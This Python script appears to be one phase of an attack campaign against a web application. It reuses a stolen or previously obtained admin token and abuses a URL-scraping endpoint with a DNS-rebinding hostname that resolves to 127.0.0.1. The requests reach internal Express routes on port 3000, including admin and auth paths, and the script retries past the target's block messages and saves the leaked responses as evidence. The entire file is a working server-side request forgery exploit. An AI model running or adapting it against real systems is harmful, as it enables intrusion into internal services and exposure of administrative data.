#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase17: probe internal Express (:3000) via DNS-rebinding SSRF and record reflected parse fields."""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
HOST = "68f89c4b.7f000001.rbndr.us"
PATHS = [
    "/",
    "/api/settings/public/site_name",
    "/api/license/info",
    "/api/auth/me",
    "/api/admin/monitoring/dashboard",
    "/q7k2nonexistent",
    "/api/q7k2nonexistent",
    "/api/auth/login",
]
out = []
for path in PATHS:
    ev = []
    for i in range(8):
        url = "http://%s:3000%s" % (HOST, path)
        r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=30)
        j = jbody(r, 800)
        msg = (j or {}).get("msg") or ""
        ev.append({"i": i, "ms": r.get("ms"), "body": j})
        print(path, i, r.get("ms"), json.dumps(j, ensure_ascii=False)[:300], flush=True)
        time.sleep(0.25)
        if "不允许访问" in msg or "network timeout" in msg:
            continue
        break
    out.append({"path": path, "events": ev})
    json.dump(out, open(os.path.join(HERE, "evidence", "p17_rebind_internal_paths.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
